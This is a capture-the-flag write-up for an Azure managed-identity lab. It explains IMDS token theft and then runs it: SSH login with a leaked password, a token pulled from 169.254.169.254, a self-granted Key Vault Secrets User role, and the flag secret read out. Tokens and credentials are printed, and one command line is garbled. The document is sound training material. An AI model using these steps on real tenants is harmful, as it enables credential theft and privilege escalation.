# Defending Azure: Eyes Wide Shut

### Task 1 - Introduction

In this challenge, as a cloud pentester, you will **recon and attack an Azure tenant** to see if you can discover the attack path and move laterally to other resources.

**High-Level Guidance**

- Perform **reconnaissance**
- Identify **attack paths**
- Determine your **course of action**
- **Attack**

**Rules of Engagement (ROE)**

Even if you can after successful privilege escalation or lateral movement:

- Do NOT create additional users
- Do NOT modify existing users
- Do NOT temper with this Azure tenant by any means
- This is a shared training tenant, and hence, respect the integrity of the environment
- Leave it as you found it

### Task 2 - Managed Identities

A managed identity is a special type of service principal that can only be used with Azure resources. It provides an identity for applications to use when connecting to services that support Entra ID authentication. By using managed identities, developers can avoid managing credentials manually, simplifying security and reducing potential risks.

For instance, suppose we want the managed identity assigned to our Azure lab machine (VM) to access a Key Vault. All we need to do is assign the appropriate **RBAC (Role-Based Access Control)** role. When the VM attempts to access the Key Vault, it receives a token from the **Instance Metadata Service (IMDS)** a backend service running on all Azure VMs. This service detects the attached managed identity and handles authentication automatically without requiring any hardcoded credentials.

**Types of Managed Identities**

**System-Assigned Managed Identity**

- Automatically created and tied to a specific Azure resource (e.g., Lab Machine, App Service).
- When the resource is deleted, the identity is also deleted.
- Only one system-assigned identity per resource.

**User-Assigned Managed Identity**

- Created as a standalone Azure resource.
- Can be assigned to one or more Azure resources.
- Managed independently of the lifecycle of the resources it's assigned to.

**Key Benefits**

- **No credential management:** Azure handles credential rotation and storage.
- **Improved security:** Reduces the risk of leaking secrets or keys.
- **Simplified access control:** Can be granted permissions via Azure RBAC or Entra ID.

**Answer the questions below**

> What type of managed identity's life cycle is independent from the resource?
> 

User-assigned

### Task 3 - Attack Scenarios

Managed identities in Azure are a powerful feature that improves security by eliminating the need to manage secrets or credentials manually. However, like any access control mechanism, **if misconfigured or compromised**, they can be abused by attackers.

Here are several ways **Managed Identities (MIs)** can be exploited in an attack scenario:

**1. Privilege Escalation via Over-Permissioned Managed Identities**

If a managed identity is assigned overly permissive roles (e.g., `Contributor`, `Owner`, or `Key Vault Administrator`), an attacker who gains access to that identity (e.g., via a compromised VM or App Service) can perform high-privilege actions:

- Access secrets in Azure Key Vault
- Modify or delete Azure resources
- Deploy new infrastructure

**2. Lateral Movement Between Resources**

Once an attacker compromises a resource (such as a VM or container), they can use the managed identity token from the **Instance Metadata Service (IMDS)** to:

- Access other Azure services (e.g., storage, databases, Key Vaults)
- Move to other services where the identity has access, facilitating further exploitation

**3. Token Theft via the IMDS (Instance Metadata Service) Endpoint**

Azure VMs and other compute resources expose the IMDS endpoint at `http://169.254.169.254/`. If an attacker gains access to the machine (even via limited command execution), they can:

- Query IMDS to obtain an access token for the managed identity
- Use this token to access any Azure resource the identity is authorized for

**4. Persistence Through Managed Identity Abuse**

If an attacker compromises a resource and that resource's managed identity has write access to automation accounts, Logic Apps, or Functions, they could:

- Create persistent scripts or backdoors
- Establish scheduled tasks that keep calling external C2 (command and control) servers

**5. Misuse of User-Assigned Managed Identities (UAMI)**

User-assigned MIs can be attached/detached from different resources. If an attacker finds a UAMI with high privileges:

- They could attach it to a compromised resource (like a VM they control)
- Use the new token to escalate privileges or exfiltrate data

**Answer the questions below**

> Where can the attackers obtain a token of managed identity if a resource is compromised?
> 

Instance Metadata Service

### Task 4 - Attack

**Lab Scenario**

- During the reconnaissance, you came across a password: `WhereIsMyMind$#@!`
- You don't know much about which permissions you have on the Azure Portal.
- You don't know much about which resources you can access on the Azure Portal.
- All you have is a compromised password!
- How far can you go with it?
- Which attack path(s) can you discover and how will you exploit it?

**Steps:** 

We access the Microsoft Azure dashboard and navigate to **Resources** or **All resources**.

<img width="1404" height="576" alt="image" src="https://github.com/user-attachments/assets/091dd915-a935-4675-ab0d-02c5c990bf7a" />

Under **All resources** in Microsoft Azure, we'll find a Linux VM.

<img width="1378" height="922" alt="image 1" src="https://github.com/user-attachments/assets/58b809cd-6766-46ba-bc0f-fe198dfb52f3" />

Selecting that resource, locate the admin username on the **Connect**, along with its public IP address `172.172.168.57`

<img width="1000" height="735" alt="image 2" src="https://github.com/user-attachments/assets/cc624809-3186-42f7-b3d6-03f5a963adb6" />

The username can be found under the **Reset password** blade. This gives us the username `azureuser`, with the password gathered during the scenario's reconnaissance phase.

```
azureuser:WhereIsMyMind$#@!
```

Using the collected credentials, we authenticate over SSH to the target VM and gain access, running `ssh azureuser@172.172.168.57` from a terminal.

```bash
[burak@burak Desktop]$ ssh azureuser@172.172.168.57
The authenticity of host '172.172.168.57 (172.172.168.57)' can't be established.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
azureuser@172.172.168.57's password: 
 
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-1020-azure x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
```

I did a query to the local Azure Managed Identity endpoint to retrieve an access token for the Azure Resource Manager API.

```bash
azureuser@LinuxVM:~$ curl "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2017-09-01" -H secret:$IDENTITY_HEADER
```

Then I checked the environment variables on the VM to retrieve the `IDENTITY_ENDPOINT` URL and `IDENTITY_HEADER` secret needed to query the local Azure Managed Identity endpoint.

```bash
azureuser@LinuxVM:~$ env | grep -E 'IDENTITY_ENDPOINT|IDENTITY_HEADER'
```

I did a request to the Azure Instance Metadata Service (IMDS) endpoint (`169.254.169.254`) from the VM to obtain a Bearer access token for the Azure Resource Manager API.

```bash
azureuser@LinuxVM:~$ curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

{"access_token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IkVnRE9VM09jVnB4WTdRV1hLRGlHZXNkWmlnMCIsImtpZCI6IkVnRE9VM09jVnB4WTdRV1hLRGlHZXNkWmlnMCJ9.eyJhdWQiOiJodHRwczovL21hbmFnZW1lbnQuYXp1cmUuY29tLyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0LzkxNzE2YTlhLWY4ZmYtNDkwZi04ZjNhLWYyZTZkYTZlMTE2NS8iLCJpYXQiOjE3OTg2MjE3MjksIm5iZiI6MTc5ODYyMTcyOSwiZXhwIjoxNzk4NzA4NDI5LCJhaW8iOiJBWlFBYS84ZkFBQUFQN0hacWdVUEtXaHBvVjF4TjY4dkh5Y3YvTXpqOHlYTnA2bmc5Uy9xQlovemtZRlFoTmltd2NjdVJzUTVsVk9yMmYraXB5UnBJTTB0c0xoczNmZGU1N0U3SlhQWkN6cm0rbUhabUM5c25tVG9ENEJYNjNKSXBwamNTZUQydTZ6MmNOeEc2dTRRcUNDczZQTkxXY05xNzdqUlhIb0k3U2RmQ1hUQndSZWNJdXhhY3kwdjBTYjVrdWp1L0grU3oxaGQiLCJhcHBpZCI6IjVkMTMwMWZiLTNmY2UtNDM2ZC1iMjdlLTJlMjAxMjIxMTBmZiIsImFwcGlkYWNyIjoiMiIsImlkcCI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0LzkxNzE2YTlhLWY4ZmYtNDkwZi04ZjNhLWYyZTZkYTZlMTE2NS8iLCJpZHR5cCI6ImFwcCIsIm9pZCI6IjNhNzU3Njg3LTcwZmItNDEzNi1hY2RmLTAzMTNhYWNlOWJlNiIsInJoIjoiMS5BY29BbW1weGtmXzREMG1QT3ZMbTJtNFJaVVpJZjNrQXV0ZFB1a1Bhd2ZqMk1CTUFBQURLQUEuIiwic3ViIjoiM2E3NTc2ODctNzBmYi00MTM2LWFjZGYtMDMxM2FhY2U5YmU2IiwidGlkIjoiOTE3MTZhOWEtZjhmZi00OTBmLThmM2EtZjJlNmRhNmUxMTY1IiwidXRpIjoiQzdNZkVDNGttRWlYd2dhN0JfSWlBQSIsInZlciI6IjEuMCIsIndpZHMiOlsiMDk5N2ExZDAtMGQxZC00YWNiLWI0MDgtZDVjYTczMTIxZTkwIl0sInhtc19hY3RfZmN0IjoiMyA5IiwieG1zX2F1ZF9ndWlkIjoiNzk3ZjQ4NDYtYmEwMC00ZmQ3LWJhNDMtZGFjMWY4ZjYzMDEzIiwieG1zX2Z0ZCI6Ik1fQ2YtSVN4ekdIeHpQNXRjQ2huSHJvcW45N3EzU0tFT0FsTGpOVzNpbmtCZFhObFlYTjBMV1J6YlhNIiwieG1zX2lkcmVsIjoiMjAgNyIsInhtc19taXJpZCI6Ii9zdWJzY3JpcHRpb25zLzliYTMwMjY0LWY3N2EtNGQ0NS1iZDJhLWM4ZjUyNzM5NTlmNi9yZXNvdXJjZWdyb3Vwcy9yZy12bWxhYi0xMjMwODc0Ni9wcm92aWRlcnMvTWljcm9zb2Z0LkNvbXB1dGUvdmlydHVhbE1hY2hpbmVzL0xpbnV4Vk0iLCJ4bXNfcmQiOiIwLkFVb0F0ZjhLQmdnQ0VnTEtBUklVQ0FrU0VPWEVnWjRtNmYxTWdmdVZRWnFaQUtjU0ZBZ0lFaEJHU0g5NUFMclhUN3BEMnNINDlqQVRFaFFJQ3hJUVlQcWRGZU4xUFlQQ2ZJbldNcGtDSnciLCJ4bXNfc3ViX2ZjdCI6IjkgMyIsInhtc190Y2R0IjoiMTcxMTk5MzE1OSJ9.OGiqN5e8ygd1EQyyLTFY8N5RBtIISvwvm20FeEQRfQBqwfjapHZJ2PcXONUcw4D6CtdkfJrsyqPoXK8Q1f5unAPgHjTJpBDwJSLFUldEzv5D_906qaxM_vwsXJV-tyhcnDFOSu1wiDVD1P_hA3HTf6UwV0WiBpy8pekD1oYhEHMCRWrx_4n24fEmZ2UwocHYYeEtGJwoxhDx5TrSAge6GtlQjvTL9kcg_ZX63rh-DUuRPLfakpmtlaUuiQ_uzpbVeA34AvmFICZHvp18xJ3BOWyY52mAqS6BNgLK_NU5uitgFIJoFyRvAcUy8kEWY8OHdQyX4lQrglsdDHD27w1HOg","client_id":"5d1301fb-3fce-436d-b27e-2e20122110ff","expires_in":"86400","expires_on":"1798708429","ext_expires_in":"86399","not_before":"1798621729","resource":"https://management.azure.com/","token_type":"Bearer"}azureuser@LinuxVMcurl "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2017-09-01" -H secret:$IDENTITY_HEADERADER
```

Then I did a case-insensitive environment variable search on the VM for `identity` or `msi` to check if any Managed Service Identity configuration values were set.

```bash
azureuser@LinuxVM:~$ env | grep -iE 'identity|msi'
```

I installed the Azure CLI on the Ubuntu VM by piping Microsoft's official installation script directly into `sudo bash`.

```bash
azureuser@LinuxVM:~$ curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
Hit:1 http://azure.archive.ubuntu.com/ubuntu noble InRelease
Get:2 http://azure.archive.ubuntu.com/ubuntu noble-updates InRelease [126 kB]
Get:52 http://azure.archive.ubuntu.com/ubuntu noble-security/multiverse amd64 c-n-f Metadata [468 B]
Fetched 39.3 MB in 4s (8824 kB/s) 
                          
Reading package lists... Done
Reading state information... Done
gnupg set to manually installed.
lsb-release set to manually installed.
  
Scanning candidates...                                        Scanning linux images...                                                                           
The following NEW packages will be installed:  azure-cli

```

I ran a Key Vault lookup (`az keyvault show`), authenticated the Linux VM with its system-assigned managed identity (`az login --identity`), and verified the active **Az-Subs-Challenges-Labs** subscription (`az account show`).

```bash
azureuser@LinuxVM:~$  az keyvault show --name akv-07304698 --resource-group rg-07304698

azureuser@LinuxVM:~$ az login --identity
[
  {
    "environmentName": "AzureCloud",
    "homeTenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
    "id": "9ba30264-f77a-4d45-bd2a-c8f5273959f6",
    "isDefault": true,
    "managedByTenants": [],
    "name": "Az-Subs-Challenges-Labs",
    "state": "Enabled",
    "tenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
    "user": {
      "assignedIdentityInfo": "MSI",
      "name": "systemAssignedIdentity",
      "type": "servicePrincipal"
    }
  }
]

azureuser@LinuxVM:~$ az account show
{
  "environmentName": "AzureCloud",
  "homeTenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
  "id": "9ba30264-f77a-4d45-bd2a-c8f5273959f6",
  "isDefault": true,
  "managedByTenants": [],
  "name": "Az-Subs-Challenges-Labs",
  "state": "Enabled",
  "tenantId": "91716a9a-f8ff-490f-8f3a-f2e6da6e1165",
  "user": {
    "assignedIdentityInfo": "MSI",
    "name": "systemAssignedIdentity",
    "type": "servicePrincipal"
  }
}
```

I authenticated the Linux VM using its system-assigned managed identity and confirmed it was connected to the **Az-Subs-Challenges-Labs** subscription. However, when I tried to inspect Key Vault `akv-07304698` with `az keyvault show`, it failed with `AuthorizationFailed` because the managed identity lacks the `Microsoft.KeyVault/vaults/read` RBAC permission on that resource.

```bash
azureuser@LinuxVM:~$ az keyvault show --name akv-07304698 --resource-group rg-07304698

(AuthorizationFailed) The client '5d1301fb-3fce-436d-b27e-2e20122110ff' with object id '3a757687-70fb-4136-acdf-0313aace9be6' does not have authorization to perform action 'Microsoft.KeyVault/vaults/read' over scope '/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-07304698/providers/Microsoft.KeyVault/vaults/akv-07304698' or the scope is invalid. If access was recently granted, please refresh your credentials.
Code: AuthorizationFailed
Message: The client '5d1301fb-3fce-436d-b27e-2e20122110ff' with object id '3a757687-70fb-4136-acdf-0313aace9be6' does not have authorization to perform action 'Microsoft.KeyVault/vaults/read' over scope '/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-07304698/providers/Microsoft.KeyVault/vaults/akv-07304698' or the scope is invalid. If access was recently granted, please refresh your credentials.

```

I listed the resource groups, Key Vaults, and resources in the active subscription, finding `rg-vmlab-12308746` in `eastus`, Key Vault `akv-12308746-604041`, and the `LinuxVM` networking/compute/disk resources.

```bash
azureuser@LinuxVM:~$ az group list -o table
az keyvault list -o table
az resource list -o table
Name               Location    Status
-----------------  ----------  ---------
rg-vmlab-12308746  eastus      Succeeded
Location    Name               ResourceGroup
----------  -------------------  -----------------
eastus      akv-12308746-604041  rg-vmlab-12308746
Name                                            ResourceGroup      Location    Type                                     Status
----------------------------------------------  -----------------  ----------  ---------------------------------------  ---------
akv-12308746-604041                             rg-vmlab-12308746  eastus      Microsoft.KeyVault/vaults                Succeeded
LinuxVMVNET                                     rg-vmlab-12308746  eastus      Microsoft.Network/virtualNetworks        Succeeded
LinuxVMPublicIP                                 rg-vmlab-12308746  eastus      Microsoft.Network/publicIPAddresses      Succeeded
LinuxVMNSG                                      rg-vmlab-12308746  eastus      Microsoft.Network/networkSecurityGroups  Succeeded
LinuxVMVMNic                                    rg-vmlab-12308746  eastus      Microsoft.Network/networkInterfaces      Succeeded
LinuxVM                                         rg-vmlab-12308746  eastus      Microsoft.Compute/virtualMachines        Succeeded
LinuxVM_disk1_ea434659cf144bfb9a120acaea4cf0bf  RG-VMLAB-12308746  eastus      Microsoft.Compute/disks                  Succeeded
```

I tried to list secrets from and inspect Key Vault `akv-07304698`, which failed with DNS resolution and not-found errors because the vault does not exist in the current subscription,only `akv-12308746-604041` is present.

```bash
azureuser@LinuxVM:~$ az keyvault secret list --vault-name akv-07304698
HTTPSConnection(host='akv-07304698.vault.azure.net', port=443): Failed to resolve 'akv-07304698.vault.azure.net' ([Errno -2] Name or service not known)

azureuser@LinuxVM:~$ az keyvault list -o table
az keyvault show --name akv-07304698 --query vaultUri -o tsv
Location    Name                 ResourceGroup
----------  -------------------  -----------------
eastus      akv-12308746-604041  rg-vmlab-12308746
The Vault 'akv-07304698' not found within subscription.

```

I tried to list secrets in Key Vault `akv-12308746-604041`, and it failed with `Forbidden` (`ForbiddenByRbac`) because the VM's managed identity lacks data-plane RBAC permission (`Microsoft.KeyVault/vaults/secrets/readMetadata/action`).

```bash

azureuser@LinuxVM:~$ az keyvault secret list --vault-name akv-12308746-604041 -o table
(Forbidden) Caller is not authorized to perform action on resource.
If role assignments, deny assignments or role definitions were changed recently, please observe propagation time.
Caller: appid=5d1301fb-3fce-436d-b27e-2e20122110ff;oid=3a757687-70fb-4136-acdf-0313aace9be6;iss=https://sts.windows.net/91716a9a-f8ff-490f-8f3a-f2e6da6e1165/
Action: 'Microsoft.KeyVault/vaults/secrets/readMetadata/action'
Resource: '/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12308746/providers/microsoft.keyvault/vaults/akv-12308746-604041'
Assignment: (not found)
DenyAssignmentId: null
DecisionReason: null 
Vault: akv-12308746-604041;location=eastus

Code: Forbidden
Message: Caller is not authorized to perform action on resource.
If role assignments, deny assignments or role definitions were changed recently, please observe propagation time.
Caller: appid=5d1301fb-3fce-436d-b27e-2e20122110ff;oid=3a757687-70fb-4136-acdf-0313aace9be6;iss=https://sts.windows.net/91716a9a-f8ff-490f-8f3a-f2e6da6e1165/
Action: 'Microsoft.KeyVault/vaults/secrets/readMetadata/action'
Resource: '/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12308746/providers/microsoft.keyvault/vaults/akv-12308746-604041'
Assignment: (not found)
DenyAssignmentId: null
DecisionReason: null 
Vault: akv-12308746-604041;location=eastus

Inner error: {
    "code": "ForbiddenByRbac"
}
```

I tried to list RBAC role assignments using an empty `$SCOPE` variable, which threw a usage error and then verified I was still signed in to the **Az-Subs-Challenges-Labs** subscription.

```bash
azureuser@LinuxVM:~$ az role assignment list --scope "$SCOPE" -o table

az account show -o table
usage error: --scope can't be an empty string. Either omit it or provide a non-empty string.
EnvironmentName    HomeTenantId                          IsDefault    Name                     State    TenantId
-----------------  ------------------------------------  -----------  -----------------------  -------  ------------------------------------
AzureCloud         91716a9a-f8ff-490f-8f3a-f2e6da6e1165  True         Az-Subs-Challenges-Labs  Enabled  91716a9a-f8ff-490f-8f3a-f2e6da6e1165
```

I checked the RBAC role assignments on Key Vault `akv-12308746-604041`—finding only `Key Vault Data Access Administrator` for `5d1301fb-3fce-436d-b27e-2e20122110ff`—and then assigned **Key Vault Secrets User** to the VM's system-assigned managed identity (`3a757687-70fb-4136-acdf-0313aace9be6`).

```bash
azureuser@LinuxVM:~$ az role assignment list \
  --scope "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12308746/providers/Microsoft.KeyVault/vaults/akv-12308746-604041" \
  -o table

az role assignment create \
  --role "Key Vault Secrets User" \
  --assignee-object-id "3a757687-70fb-4136-acdf-0313aace9be6" \
  --assignee-principal-type ServicePrincipal \
  --scope "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12308746/providers/Microsoft.KeyVault/vaults/akv-12308746-604041"
Principal                             Role                                 Scope
------------------------------------  -----------------------------------  --------------------------------------------------------------------------------------------------------------------------------------------
5d1301fb-3fce-436d-b27e-2e20122110ff  Key Vault Data Access Administrator  /subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourcegroups/rg-vmlab-12308746/providers/Microsoft.KeyVault/vaults/akv-12308746-604041
{
  "condition": null,
  "conditionVersion": null,
  "createdBy": null,
  "createdOn": "2026-12-30T09:33:55.887924+00:00",
  "delegatedManagedIdentityResourceId": null,
  "description": null,
  "id": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12308746/providers/Microsoft.KeyVault/vaults/akv-12308746-604041/providers/Microsoft.Authorization/roleAssignments/05953792-fa19-4134-b941-4c640bf0f61e",
  "name": "05953792-fa19-4134-b941-4c640bf0f61e",
  "principalId": "3a757687-70fb-4136-acdf-0313aace9be6",
  "principalType": "ServicePrincipal",
  "resourceGroup": "rg-vmlab-12308746",
  "roleDefinitionId": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/providers/Microsoft.Authorization/roleDefinitions/4633458b-17de-408a-b874-0445c86b69e6",
  "scope": "/subscriptions/9ba30264-f77a-4d45-bd2a-c8f5273959f6/resourceGroups/rg-vmlab-12308746/providers/Microsoft.KeyVault/vaults/akv-12308746-604041",
  "systemData": null,
  "type": "Microsoft.Authorization/roleAssignments",
  "updatedBy": "3a757687-70fb-4136-acdf-0313aace9be6",
  "updatedOn": "2026-12-30T09:33:56.130924+00:00"
}
```

I listed the secrets in Key Vault `akv-12308746-604041` and retrieved the value of `flag` (`THM{323b2ca1-a032-490e-9059-325a4e839899}`), confirming the **Key Vault Secrets User** role assignment took effect.

```bash

azureuser@LinuxVM:~$ az keyvault secret list --vault-name akv-12308746-604041 -o table
Name    Id                                                        ContentType    Enabled    Expires
------  --------------------------------------------------------  -------------  ---------  ---------
flag    https://akv-12308746-604041.vault.azure.net/secrets/flag                 True
azureuser@LinuxVM:~$ az keyvault secret show --vault-name akv-12308746-604041 --name flag --query value -o tsv
THM{323b2ca1-a032-490e-9059-325a4e839899}
```
